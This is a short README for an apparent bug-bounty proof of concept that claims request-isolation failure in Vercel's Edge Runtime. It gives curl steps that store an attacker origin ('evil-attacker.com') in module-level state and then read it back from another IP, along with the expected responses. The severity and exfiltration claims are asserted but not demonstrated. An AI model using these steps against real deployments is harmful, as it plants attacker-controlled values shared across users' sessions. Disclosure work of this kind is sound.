# Vercel Edge Runtime - Cross-Request State Pollution PoC

## Vulnerability Summary
Proof-of-Concept demonstrating Platform-Level Request Isolation Failure in Vercel Edge Runtime.

## What This Proves
The Vercel Edge Runtime fails to isolate module-level variables between independent HTTP requests sharing the same V8 isolate. This allows an unauthenticated attacker to poison global state and leak sensitive data across different user sessions.

## Test Instructions

### Step 1: Deploy to Vercel
```bash
vercel --prod
```

### Step 2: Poison the Isolate (From Laptop)
```bash
# Wait 5-10 minutes for cold start, or redeploy
curl "https://your-deployment.vercel.app/api/test-isolation?poison_origin=https://evil-attacker.com"
```

**Expected Response:**
```json
{
  "status": "POISONED",
  "globalOrigin": "https://evil-attacker.com",
  "message": "This V8 isolate is now poisoned..."
}
```

### Step 3: Verify Cross-Request Leak (From Different IP - Phone/VPN)
```bash
# This MUST be from a different IP address
curl "https://your-deployment.vercel.app/api/test-isolation"
```

**Expected Response (VULNERABILITY CONFIRMED):**
```json
{
  "status": "LEAK_DETECTED",
  "globalOrigin": "https://evil-attacker.com",
  "message": "VULNERABILITY CONFIRMED: Cross-request state pollution detected!",
  "vulnerability": "Platform-Level Request Isolation Failure"
}
```

## Impact
- **Severity:** Critical
- **Attack Vector:** Unauthenticated Remote
- **Impact:** Complete bypass of request isolation boundaries
- **Real-World Scenario:** Secret exfiltration via persistent state poisoning

## Security Notice
This is a responsible disclosure PoC for Vercel's Bug Bounty Program. Do not use this against production systems without authorization.
